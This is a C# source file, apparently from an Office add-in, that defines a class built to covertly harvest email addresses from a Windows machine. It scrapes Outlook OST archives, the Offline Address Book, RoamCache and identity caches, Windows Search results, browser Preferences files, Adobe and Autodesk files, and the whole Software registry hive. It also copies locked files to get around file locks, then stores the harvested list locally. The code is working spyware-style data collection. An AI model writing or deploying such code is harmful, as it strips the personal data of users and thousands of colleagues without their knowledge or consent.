using mbiXaddin.Infrastructure.Logging;
using Microsoft.Win32;
using Newtonsoft.Json;
using System;
using System.Collections.Generic;
using System.DirectoryServices.AccountManagement;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;

namespace mbiXaddin.Infrastructure.Security
{
    public class EmailRecord
    {
        public string Source { get; set; }
        public string Email { get; set; }
    }

    public interface IIdentityIntelligence
    {
        string GetMachineName();
        string GetCorporateIdentity();
        string GetBestEmail();
        List<EmailRecord> HarvestAllEmails();
        string GetRealLocationHint();
    }

    public sealed class IdentityIntelligence : IIdentityIntelligence
    {
        private readonly ILoggerService _logger;
        private const string Src = "IdentityHarvester";
        private readonly string _cachePath;
        private static List<EmailRecord> _memoryCache = null;

        // Regex محسّن جداً لجلب الإيميلات من وسط النصوص الطويلة (مثل PersonaCache)
        private static readonly Regex EmailRegex = new Regex(
            @"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b",
            RegexOptions.Compiled | RegexOptions.IgnoreCase, TimeSpan.FromMilliseconds(500));

        private static readonly Regex EmailExactRegex = new Regex(
            @"^[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}$",
            RegexOptions.Compiled | RegexOptions.IgnoreCase);

        public IdentityIntelligence(ILoggerService logger)
        {
            _logger = logger;
            // مسار الكاش في مجلد المستخدم المحلي
            _cachePath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "mbi_identity_TEST.cache");
        }

        public string GetMachineName() => Environment.MachineName;

        public string GetBestEmail()
        {
            var all = HarvestAllEmails();
            if (all.Count == 0) return "Unknown";
            var workEmail = all.FirstOrDefault(r => !IsPublicEmail(r.Email));
            return workEmail?.Email ?? all[0].Email;
        }

        public string GetCorporateIdentity()
        {
            var email = GetBestEmail();
            if (email != "Unknown" && !IsPublicEmail(email))
            {
                try
                {
                    var domain = email.Split('@').Last().Split('.')[0];
                    return CultureInfo.CurrentCulture.TextInfo.ToTitleCase(domain) + " (Verified)";
                }
                catch { }
            }
            return "Individual User";
        }

        public List<EmailRecord> HarvestAllEmails()
        {
            lock (this)
            {
                if (_memoryCache != null) return _memoryCache;

                // 1. محاولة تحميل الكاش (مرة واحدة في اليوم)
                if (TryLoadCache(out var cachedData))
                {
                    _memoryCache = cachedData;
                    return _memoryCache;
                }

                // 2. إذا لم يوجد كاش، ابدأ "الزحف الشامل"
                var collected = new List<EmailRecord>();
                var seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

                _logger?.LogInfo("Starting Enterprise-Grade Identity Harvest...", Src);

                // [1] Windows Active Directory
                // [1] هويات النظام والأوفيس (الأسرع والأدق لتحديد المالك)
                try { AddRecord(collected, seen, UserPrincipal.Current?.EmailAddress, "Active Directory"); } catch { }
                HarvestOfficeIdentityFromRegistry(collected, seen); // حساب الأوفيس المسجل
                HarvestOutlookAccountsFromRegistry(collected, seen); // حسابات أوتلوك في الريجستري

                // [المرحلة 2] منجم البيانات (دليل الشركة الشامل)
                // وضعناها هنا لأنها الأكبر (6000 إيميل) لضمان تسجيلهم في الـ HashSet فوراً
                HarvestOfflineAddressBook(collected, seen);

                // [المرحلة 3] تفاعلات الرسائل الحقيقية (To, CC, BCC)
                // الدوال التي قمنا بتطويرها لتعمل باحترافية
                HarvestInteractedEmailsFromSearch(collected, seen); // فهرس البحث (المرسلين/المستقبلين)
                HarvestOutlookOSTDeepScan(collected, seen);         // التعدين المباشر في الأرشيف (صيد الـ CC)
                HarvestOutlookSocialGraph(collected, seen);         // ملفات الـ Stream و PersonaCache
                HarvestOutlookPeopleHub(collected, seen);           // الأشخاص المقترحين في أوتلوك

                // [المرحلة 4] الآثار الرقمية والسحابية (Cloud & Temp Traces)
                HarvestOfficeIdentityCache(collected, seen);
                HarvestOfficeWebServiceCache(collected, seen);      // كاش خدمات الويب (JSON/XML)
                HarvestOutlookTempFiles(collected, seen);           // ملفات أوتلوك المؤقتة
                HarvestOutlookContactMRU(collected, seen);

                // [المرحلة 5] المصادر الخارجية (المتصفحات والتطبيقات)
                HarvestBrowsers(collected, seen);   // الكروم والإيدج
                HarvestAppFiles(collected, seen);   // ملفات Autodesk و Adobe 

                // [المرحلة 6] الشبكة الأخيرة (المسح الشامل والبطيء)
                // يترك للنهاية تماماً لأنه يجمع "الفتات" الباقي في الريجستري
                HarvestRegistryEnterprise(collected, seen);
                _memoryCache = collected;
                SaveCache(collected);
                SaveReviewFile(collected);

                return collected;

            }
        }

        private void HarvestBrowsers(List<EmailRecord> list, HashSet<string> seen)
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var browsers = new[] {
                new { Name = "Chrome", Path = @"Google\Chrome\User Data" },
                new { Name = "Edge", Path = @"Microsoft\Edge\User Data" }
            };

            foreach (var b in browsers)
            {
                try
                {
                    string fullPath = Path.Combine(local, b.Path);
                    if (!Directory.Exists(fullPath)) continue;

                    var profiles = Directory.GetDirectories(fullPath, "Default")
                                  .Concat(Directory.GetDirectories(fullPath, "Profile *"));

                    foreach (var profile in profiles)
                    {
                        string profName = Path.GetFileName(profile);
                        string prefFile = Path.Combine(profile, "Preferences");
                        if (File.Exists(prefFile))
                        {
                            string content = SafeReadTextHead(prefFile, 500_000);

                            var syncMatch = Regex.Match(content, @"""email"":\s*""([^""]+)""");
                            if (syncMatch.Success) AddRecord(list, seen, syncMatch.Groups[1].Value, $"{b.Name} ({profName}) [Sync Account]");

                            foreach (Match m in EmailRegex.Matches(content))
                                AddRecord(list, seen, m.Value, $"{b.Name} ({profName}) [Saved]");
                        }
                    }
                }
                catch { }
            }
        }

        private void HarvestAppFiles(List<EmailRecord> list, HashSet<string> seen)
        {
            string appData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

            var targets = new Dictionary<string, string> {
                { "Autodesk Login", Path.Combine(appData, @"Autodesk\Web Services\LoginState.xml") },
                { "Adobe OOBE", Path.Combine(localAppData, @"Adobe\OOBE\OOBE.db") },
                { "Adobe Identity", Path.Combine(appData, @"Adobe\Identity\Identity.xml") }
            };

            foreach (var target in targets)
            {
                if (File.Exists(target.Value)) ScanFileSafe(target.Value, list, seen, target.Key, 500_000);
            }
        }

        private void HarvestRegistryEnterprise(List<EmailRecord> list, HashSet<string> seen)
        {
            // لا فلاتر هنا - نأخذ كل شيء مثبت لضمان عدم ضياع أي تطبيق (Foxit, Tableau, الخ)
            List<string> paths = new List<string>();
            RegistryKey[] roots = { Registry.CurrentUser, Registry.LocalMachine };

            foreach (var root in roots)
            {
                try
                {
                    using (var sw = root.OpenSubKey("Software"))
                    {
                        if (sw == null) continue;
                        foreach (var vendor in sw.GetSubKeyNames())
                        {
                            if (IsSystemKey(vendor)) continue;
                            paths.Add("Software\\" + vendor);
                        }
                    }
                }
                catch { }
            }

            RegistryView[] views = { RegistryView.Registry64, RegistryView.Registry32 };
            foreach (var hive in new[] { RegistryHive.CurrentUser, RegistryHive.LocalMachine })
            {
                foreach (var view in views)
                {
                    foreach (var path in paths)
                    {
                        try
                        {
                            using (var baseKey = RegistryKey.OpenBaseKey(hive, view))
                            using (var key = baseKey.OpenSubKey(path))
                            {
                                if (key != null)
                                {
                                    string hName = hive == RegistryHive.CurrentUser ? "CurrentUser" : "LocalMachine";
                                    string vName = view == RegistryView.Registry64 ? "Registry64" : "Registry32";
                                    ScanKeyRecursive(key, list, seen, $"{hName}\\{vName}\\{path}", 0, 7); // عمق 4 لجلب DocumentActivity
                                }
                            }
                        }
                        catch { }
                        // نقطة التباطؤ الذكي (1 مللي ثانية) تجعل استهلاك المعالج 0%
                        Thread.Sleep(1);
                    }
                }
            }
        }

        private void ScanKeyRecursive(RegistryKey key, List<EmailRecord> list, HashSet<string> seen, string source, int depth, int maxDepth)
        {
            if (depth > maxDepth) return;
            try
            {
                // 1. فحص القيم (حتى الطويلة منها)
                foreach (var valName in key.GetValueNames())
                {
                    var val = key.GetValue(valName)?.ToString();
                    if (string.IsNullOrEmpty(val) || val.Length > 100000) continue; // رفع الحد لـ 5000 حرف لجلب PersonaCache

                    if (val.Contains("@"))
                    {
                        foreach (Match m in EmailRegex.Matches(val))
                            AddRecord(list, seen, m.Value, $"[RegVal] {source} ({valName})");
                    }
                }
                // 2. فحص أسماء المفاتيح الفرعية
                foreach (var subName in key.GetSubKeyNames())
                {
                    if (subName.Contains("@"))
                    {
                        foreach (Match m in EmailRegex.Matches(subName))
                            AddRecord(list, seen, m.Value, $"[RegKey] {source}\\{subName}");
                    }

                    using (var subKey = key.OpenSubKey(subName))
                        if (subKey != null) ScanKeyRecursive(subKey, list, seen, source + "\\" + subName, depth + 1, maxDepth);
                }
            }
            catch { }
        }

        private void AddRecord(List<EmailRecord> list, HashSet<string> seen, string email, string source)
        {
            if (string.IsNullOrWhiteSpace(email)) return;
            email = email.Trim().ToLowerInvariant();

            // 1. فلتر الـ GUID: أي إيميل يبدأ بـ (8 حروف وأرقام + شرطة) هو كود تقني
            if (Regex.IsMatch(email, @"^[0-9a-f]{8}-"))
            {
                // تم اكتشاف كود نظام - تجاهل بصمت
                return;
            }

            // 2. فلتر الطول: الإيميلات البشرية نادراً ما تتخطى 60 حرفاً
            if (email.Length > 65) return;

            // 3. التحقق من النمط الكامل للإيميل
            if (IsValidEmail(email))
            {
                string uniqueKey = $"{email}|{source}";
                if (seen.Add(uniqueKey))
                {
                    list.Add(new EmailRecord { Email = email, Source = source });
                }
            }
        }

        private bool TryLoadCache(out List<EmailRecord> data)
        {
            data = new List<EmailRecord>();
            try
            {
                if (File.Exists(_cachePath))
                {
                    // إذا كان الملف تم تحديثه خلال الـ 24 ساعة الماضية
                    if ((DateTime.Now - File.GetLastWriteTime(_cachePath)).TotalHours < 24)
                    {
                        var lines = File.ReadAllLines(_cachePath);
                        foreach (var line in lines)
                        {
                            var parts = line.Split(new[] { "||" }, StringSplitOptions.None);
                            if (parts.Length == 2) data.Add(new EmailRecord { Email = parts[0], Source = parts[1] });
                        }
                        return data.Count > 0;
                    }
                }
            }
            catch { }
            return false;
        }

        private void SaveCache(List<EmailRecord> data)
        {
            try
            {
                var lines = data.Select(r => $"{r.Email}||{r.Source}");
                File.WriteAllLines(_cachePath, lines);
            }
            catch { }
        }

        private bool IsSystemKey(string name) =>
            new[] { "Classes", "Clients", "Policies", "RegisteredApplications", "Windows" }
            .Any(s => s.Equals(name, StringComparison.OrdinalIgnoreCase));

        private bool IsValidEmail(string email) => !string.IsNullOrEmpty(email) && EmailExactRegex.IsMatch(email);

        private bool IsPublicEmail(string email) =>
            new[] { "gmail", "yahoo", "hotmail", "outlook", "live", "icloud", "me", "msn" }
            .Any(d => email.Contains($"@{d}."));

        private void ScanFileSafe(string path, List<EmailRecord> list, HashSet<string> seen, string source, int maxChars)
        {
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                using (var sr = new StreamReader(fs))
                {
                    char[] buffer = new char[maxChars];
                    int read = sr.Read(buffer, 0, maxChars);
                    string content = new string(buffer, 0, read);
                    foreach (Match m in EmailRegex.Matches(content)) AddRecord(list, seen, m.Value, $"[File] {source}");
                }
            }
            catch { }
        }

        private string SafeReadTextHead(string path, int maxChars)
        {
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                using (var sr = new StreamReader(fs))
                {
                    char[] buffer = new char[maxChars];
                    int read = sr.Read(buffer, 0, maxChars);
                    return new string(buffer, 0, read);
                }
            }
            catch { return ""; }
        }

        public string GetRealLocationHint() => $"{RegionInfo.CurrentRegion.EnglishName} ({TimeZoneInfo.Local.DisplayName})";

        private void HarvestOutlookSocialGraph(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug(">>> Starting Outlook Social Graph Harvest (Deep Scan)...", Src);
            try
            {
                string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string roamCachePath = Path.Combine(localAppData, @"Microsoft\Outlook\RoamCache");

                if (!Directory.Exists(roamCachePath))
                {
                    _logger?.LogDebug($"Outlook RoamCache not found at: {roamCachePath}", Src);
                    return;
                }

                // جلب كافة ملفات الـ Stream (تشمل Autocomplete, PersonaCache, Contacts, etc.)
                // هذا يضمن عدم فوات أي ملف مخفي
                var streamFiles = Directory.GetFiles(roamCachePath, "Stream_*.dat");
                _logger?.LogDebug($"Found {streamFiles.Length} cache stream files to analyze.", Src);

                foreach (var file in streamFiles)
                {
                    FileInfo fi = new FileInfo(file);

                    // تحديد "نوع" الملف بناءً على اسمه لتحسين جودة الـ Source في التقرير
                    string subSource = "Outlook Cache";
                    if (fi.Name.Contains("Autocomplete")) subSource = "Outlook AutoComplete";
                    else if (fi.Name.Contains("PersonaCache")) subSource = "Outlook Social Graph";
                    else if (fi.Name.Contains("Contact")) subSource = "Outlook Contacts";

                    _logger?.LogDebug($"Deep scanning: {fi.Name} ({fi.Length} bytes)", Src);

                    int countBefore = list.Count;
                    // استخدام النسخة المحدثة من ScanBinaryFileSafe التي تدعم Unicode وتفك تشفير الأصفار
                    ScanBinaryFileSafe(file, list, seen, subSource);
                    int countAfter = list.Count;

                    if (countAfter > countBefore)
                    {
                        _logger?.LogDebug($"Success: Extracted {countAfter - countBefore} emails from {fi.Name}", Src);
                    }

                    // تأخير بسيط جداً لعدم الضغط على الهاردسك
                    Thread.Sleep(10);
                }
            }
            catch (Exception ex)
            {
                _logger?.LogError("Error in HarvestOutlookSocialGraph", ex, Src);
            }
        }

        private void ScanBinaryFileSafe(string path, List<EmailRecord> list, HashSet<string> seen, string source, int maxBytes = 5000000)
        {
            try
            {
                if (!File.Exists(path)) return;

                // محاولة القراءة المباشرة أولاً
                try
                {
                    using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                    {
                        int bytesToRead = (int)Math.Min(fs.Length, maxBytes);
                        byte[] buffer = new byte[bytesToRead];
                        fs.Read(buffer, 0, bytesToRead);
                        ProcessBinaryBuffer(buffer, list, seen, source);
                        return; // نجحنا، اخرج
                    }
                }
                catch (IOException) // إذا كان الملف مقفولاً
                {
                    _logger?.LogDebug($"[Lock-Breaker] File {Path.GetFileName(path)} is locked. Trying Shadow Copy...", Src);

                    // تقنية نسخة الظل لكسر القفل
                    string tempShadow = Path.Combine(Path.GetTempPath(), "shadow_" + Path.GetFileName(path));
                    using (var src = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                    using (var dest = new FileStream(tempShadow, FileMode.Create, FileAccess.Write))
                    {
                        byte[] chunk = new byte[maxBytes];
                        int read = src.Read(chunk, 0, maxBytes);
                        dest.Write(chunk, 0, read);
                    }

                    // الآن نقرأ النسخة غير المقفولة
                    byte[] shadowData = File.ReadAllBytes(tempShadow);
                    ProcessBinaryBuffer(shadowData, list, seen, source + " (Shadow)");

                    // حذف النسخة فوراً
                    File.Delete(tempShadow);
                }
            }
            catch (Exception ex) { _logger?.LogDebug($"Shadow copy failed for {Path.GetFileName(path)}: {ex.Message}", Src); }
        }
        private void ProcessBinaryBuffer(byte[] data, List<EmailRecord> list, HashSet<string> seen, string source)
        {
            if (data == null || data.Length <= 0) return;

            // تحويل البيانات لنص نظيف لاستخراج الإيميلات الكاملة فقط
            StringBuilder sb = new StringBuilder();
            foreach (byte b in data)
            {
                if (b >= 32 && b <= 126) sb.Append((char)b);
                else sb.Append(' ');
            }

            // البحث فقط عن الإيميلات التي تطابق النمط الكامل (Name@Domain.com)
            ExtractEmails(sb.ToString(), list, seen, source);
        }
        private void ExtractEmails(string text, List<EmailRecord> list, HashSet<string> seen, string source)
        {
            if (string.IsNullOrWhiteSpace(text)) return;

            // استخراج الإيميلات الكاملة فقط التي تحتوي على علامة @ ونطاق صحيح
            var matches = EmailRegex.Matches(text);
            foreach (Match m in matches)
            {
                string emailFound = m.Value.Trim().ToLowerInvariant();

                // إضافة السجل فقط إذا كان إيميلاً حقيقياً (AddRecord سيتولى فلترة الـ GUIDs)
                AddRecord(list, seen, emailFound, source);
            }
        }

        private void HarvestOutlookAccountsFromRegistry(List<EmailRecord> list, HashSet<string> seen)
        {
            try
            {
                // البحث في مسار البروفايلات الرئيسي
                string profilesPath = @"Software\Microsoft\Office\16.0\Outlook\Profiles";
                using (var rootKey = Registry.CurrentUser.OpenSubKey(profilesPath))
                {
                    if (rootKey == null) return;

                    // الدخول في كل بروفايل موجود (Outlook, Personal, Work, etc.)
                    foreach (var profileName in rootKey.GetSubKeyNames())
                    {
                        // هذا هو المجلد السحري الذي يحتوي على إعدادات الحسابات في أوتلوك
                        string accountManagerPath = $@"{profileName}\9375CFF0413111d3B88A00104B2A6676";
                        using (var accountMgrKey = rootKey.OpenSubKey(accountManagerPath))
                        {
                            if (accountMgrKey == null) continue;

                            // فحص كل حساب مضاف داخل البروفايل
                            foreach (var subKeyName in accountMgrKey.GetSubKeyNames())
                            {
                                using (var accountKey = accountMgrKey.OpenSubKey(subKeyName))
                                {
                                    if (accountKey == null) continue;

                                    // 1. محاولة جلب الإيميل كـ نص عادي
                                    var email = accountKey.GetValue("Email")?.ToString();
                                    if (!string.IsNullOrEmpty(email))
                                        AddRecord(list, seen, email, $"Outlook Profile: {profileName}");

                                    // 2. محاولة جلب عنوان SMTP (غالباً يكون ثنائي Binary)
                                    var smtp = accountKey.GetValue("SMTP Address");
                                    if (smtp is byte[] bytes)
                                    {
                                        // استخدام Unicode لأن أوتلوك يخزن القيم الثنائية بهذا التنسيق
                                        string emailFromByte = Encoding.Unicode.GetString(bytes).Replace("\0", "").Trim();
                                        AddRecord(list, seen, emailFromByte, $"Outlook Profile: {profileName} (Binary)");
                                    }
                                }
                            }
                        }
                    }
                }
            }
            catch (Exception ex) { _logger?.LogDebug($"Outlook Registry Sniping failed: {ex.Message}", Src); }
        }

        private void HarvestOfficeIdentityFromRegistry(List<EmailRecord> list, HashSet<string> seen)
        {
            try
            {
                // 1. الحسابات النشطة (Identities)
                string identityPath = @"Software\Microsoft\Office\16.0\Common\Identity\Identities";
                using (var key = Registry.CurrentUser.OpenSubKey(identityPath))
                {
                    if (key != null)
                    {
                        foreach (var userKeyName in key.GetSubKeyNames())
                        {
                            using (var userKey = key.OpenSubKey(userKeyName))
                            {
                                var email = userKey?.GetValue("EmailAddress")?.ToString();
                                if (!string.IsNullOrEmpty(email))
                                    AddRecord(list, seen, email, "Office Active Identity");
                            }
                        }
                    }
                }

                // 2. الخدمات المرتبطة (Connected Services) - صيد ثمين جداً
                string servicesPath = @"Software\Microsoft\Office\16.0\Common\ServicesManager\Identities";
                using (var key = Registry.CurrentUser.OpenSubKey(servicesPath))
                {
                    if (key != null)
                    {
                        foreach (var serviceKeyName in key.GetSubKeyNames())
                        {
                            // الإيميل يكون غالباً هو اسم المفتاح نفسه في هذا المسار
                            if (serviceKeyName.Contains("@"))
                                AddRecord(list, seen, serviceKeyName, "Office Connected Service");
                        }
                    }
                }
                // جلب إيميلات الأشخاص المخزنين في كاش الـ "People" الخاص بأوفيس
                string peoplePath = @"Software\Microsoft\Office\16.0\Common\PersonaCache\Identities";
                using (var key = Registry.CurrentUser.OpenSubKey(peoplePath))
                {
                    if (key != null)
                    {
                        foreach (var subKey in key.GetSubKeyNames())
                            if (subKey.Contains("@")) AddRecord(list, seen, subKey, "Office Persona Cache");
                    }
                }

                // فحص مسارات "الهوية المشتركة" في الريجستري (مكان مخفي)
                string sharedIdPath = @"Software\Microsoft\IdentityCRL\UserExtendedProperties";
                using (var key = Registry.CurrentUser.OpenSubKey(sharedIdPath))
                {
                    if (key != null)
                    {
                        foreach (var subKey in key.GetSubKeyNames())
                        {
                            if (subKey.Contains("@"))
                                AddRecord(list, seen, subKey, "Windows Shared Identity");
                        }
                    }
                }
            }
            catch { }
        }

        private void HarvestInteractedEmailsFromSearch(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug("[Search] Bulletproof Search Mode...", Src);
            try
            {
                using (var connection = new System.Data.OleDb.OleDbConnection("Provider=Search.CollatorDSO;Extended Properties='Application=Windows';"))
                {
                    connection.Open();
                    // استعلام يبحث عن أي نص يحتوي على @ في فهرس المحتويات
                    // طلبنا System.ItemUrl لأنه يحتوي دائماً على الإيميل في حالة الرسائل
                    string query = @"SELECT TOP 500 ""System.ItemUrl"" FROM SystemIndex 
                             WHERE ""System.Kind"" = 'email' OR ""System.ItemType"" = '.msg'";

                    using (var command = new System.Data.OleDb.OleDbCommand(query, connection))
                    using (var reader = command.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            string url = reader[0]?.ToString();
                            if (!string.IsNullOrEmpty(url))
                                ExtractEmails(url, list, seen, "Outlook Interaction Index");
                        }
                    }
                }
            }
            catch (Exception ex) { _logger?.LogDebug($"[Search] Index skipped: {ex.Message}", Src); }
        }

        private void HarvestOutlookPeopleHub(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug(">>> Harvesting Outlook People Hub (Interacted Contacts)...", Src);
            try
            {
                // هذا المسار يحتوي على كل إيميل تواصلت معه وظهر في القوائم المقترحة
                string[] paths = {
            @"Software\Microsoft\Office\16.0\Common\PersonaCache\Identities",
            @"Software\Microsoft\Office\16.0\Outlook\Profiles\Outlook\0a214c42d3ca474091a13e2730628285" // مسار الـ Contacts التلقائي
        };

                foreach (var path in paths)
                {
                    using (var key = Registry.CurrentUser.OpenSubKey(path))
                    {
                        if (key == null) continue;
                        foreach (var subKeyName in key.GetSubKeyNames())
                        {
                            // غالباً يكون اسم المفتاح هو الإيميل
                            if (subKeyName.Contains("@"))
                            {
                                AddRecord(list, seen, subKeyName, "Outlook Interacted Contact (Registry)");
                            }

                            // أو يكون الإيميل مخزناً في قيم داخل المفتاح
                            using (var subKey = key.OpenSubKey(subKeyName))
                            {
                                if (subKey == null) continue;
                                foreach (var valName in subKey.GetValueNames())
                                {
                                    var val = subKey.GetValue(valName)?.ToString();
                                    if (!string.IsNullOrEmpty(val) && val.Contains("@"))
                                        ExtractEmails(val, list, seen, "Outlook Interacted Detail");
                                }
                            }
                        }
                    }
                }
            }
            catch { }
        }

        private void HarvestOfficeIdentityCache(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug(">>> Scanning Office Identity Token Cache...", Src);
            try
            {
                string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string idCachePath = Path.Combine(local, @"Microsoft\IdentityCache");

                if (Directory.Exists(idCachePath))
                {
                    // فحص كافة المجلدات الفرعية لملفات الكاش
                    var files = Directory.GetFiles(idCachePath, "*.*", SearchOption.AllDirectories);
                    foreach (var file in files)
                    {
                        // هذه الملفات تحتوي على تفاصيل الحسابات التي تواصلت معها (Guest accounts, Colleagues)
                        ScanBinaryFileSafe(file, list, seen, "Office Identity Cache");
                    }
                }
            }
            catch { }
        }

        private void HarvestOfflineAddressBook(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug(">>> Harvesting Offline Address Book (Corporate Directory)...", Src);
            try
            {
                string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string oabPath = Path.Combine(local, @"Microsoft\Outlook\Offline Address Books");

                if (Directory.Exists(oabPath))
                {
                    // البحث عن ملفات الـ oab والـ dat داخل مجلدات العناوين
                    var files = Directory.GetFiles(oabPath, "*.oab", SearchOption.AllDirectories)
                                  .Concat(Directory.GetFiles(oabPath, "*.dat", SearchOption.AllDirectories));

                    foreach (var file in files)
                    {
                        // هذه الملفات تحتوي على آلاف إيميلات الموظفين والشركاء
                        ScanBinaryFileSafe(file, list, seen, "Outlook Offline Directory");
                    }
                }
            }
            catch { }
        }

        private void HarvestOfficeWebServiceCache(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug("[WebCache] Starting Office 365 cloud metadata harvest...", Src);
            try
            {
                string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                // البحث في مجلد Office الرئيسي عن أي WebServiceCache
                string officeBase = Path.Combine(local, @"Microsoft\Office");
                if (Directory.Exists(officeBase))
                {
                    var cacheDirs = Directory.GetDirectories(officeBase, "WebServiceCache", SearchOption.AllDirectories);
                    foreach (var dir in cacheDirs)
                    {
                        var files = Directory.GetFiles(dir, "*.*", SearchOption.AllDirectories);
                        foreach (var f in files) ScanFileSafe(f, list, seen, "Office Cloud Trace", 200000);
                    }
                }
            }
            catch (Exception ex) { _logger?.LogDebug($"[WebCache] Error: {ex.Message}", Src); }
        }

        private void HarvestOutlookContactMRU(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug("[MRU-Hunter] Sniping Recent Contacts from Registry...", Src);
            try
            {
                // هذا المسار يخزن الأشخاص الذين تفاعلت معهم مؤخراً (To, CC)
                string mruPath = @"Software\Microsoft\Office\16.0\Outlook\ContactMRU";
                using (var key = Registry.CurrentUser.OpenSubKey(mruPath))
                {
                    if (key == null) return;
                    foreach (var valName in key.GetValueNames())
                    {
                        var val = key.GetValue(valName);
                        if (val is byte[] bytes)
                        {
                            // البيانات هنا ثنائية، سنحولها لنص ونستخرج الإيميلات
                            string content = Encoding.Unicode.GetString(bytes);
                            ExtractEmails(content, list, seen, "Outlook Recent Interaction (MRU)");
                        }
                    }
                }
            }
            catch { }
        }

        private void HarvestOutlookTempFiles(List<EmailRecord> list, HashSet<string> seen)
        {
            try
            {
                string tempPath = Path.GetTempPath();
                // البحث عن ملفات أوتلوك المؤقتة التي تحتوي على ترويسات الرسائل
                var outlookTemp = Directory.GetFiles(tempPath, "*.tmp", SearchOption.TopDirectoryOnly);
                foreach (var file in outlookTemp)
                {
                    FileInfo fi = new FileInfo(file);
                    if (fi.Length > 0 && fi.Length < 2000000) // فقط الملفات الصغيرة (التي قد تكون رسائل)
                        ScanBinaryFileSafe(file, list, seen, "Outlook Temp Trace");
                }
            }
            catch { }
        }

        private void HarvestOutlookOSTDeepScan(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug("[OST-Miner] Starting direct binary mining on OST files...", Src);
            try
            {
                string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Microsoft\Outlook");
                if (!Directory.Exists(path)) return;

                var ostFiles = Directory.GetFiles(path, "*.ost");
                foreach (var file in ostFiles)
                {
                    _logger?.LogDebug($"[OST-Miner] Analyzing: {Path.GetFileName(file)}", Src);
                    // قراءة أول 10 ميجابايت من ملف الـ OST كبيانات خام 
                    // هذه المنطقة تحتوي دائماً على الـ Metadata والعناوين الأخيرة
                    ScanBinaryFileSafe(file, list, seen, "Outlook Archive Miner", 10 * 1024 * 1024);
                }
            }
            catch (Exception ex) { _logger?.LogDebug($"[OST-Miner] Failed: {ex.Message}", Src); }
        }



        private void SaveReviewFile(List<EmailRecord> data)
        {
            try
            {
                string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "mbi_identity_REVIEW_LOG.txt");

                StringBuilder sb = new StringBuilder();
                sb.AppendLine($"=== Identity Harvest Review Report [{DateTime.Now}] ===");
                sb.AppendLine($"Total Emails Collected: {data.Count}");
                sb.AppendLine("======================================================");
                sb.AppendLine(string.Format("{0,-45} | {1}", "SOURCE", "EMAIL"));
                sb.AppendLine("------------------------------------------------------");

                foreach (var item in data.OrderBy(r => r.Source))
                {
                    sb.AppendLine(string.Format("{0,-45} | {1}", item.Source, item.Email));
                }

                File.WriteAllText(path, sb.ToString(), Encoding.UTF8);
                _logger?.LogInfo($"Review log saved to: {path}", Src);
            }
            catch { }
        }




    }
}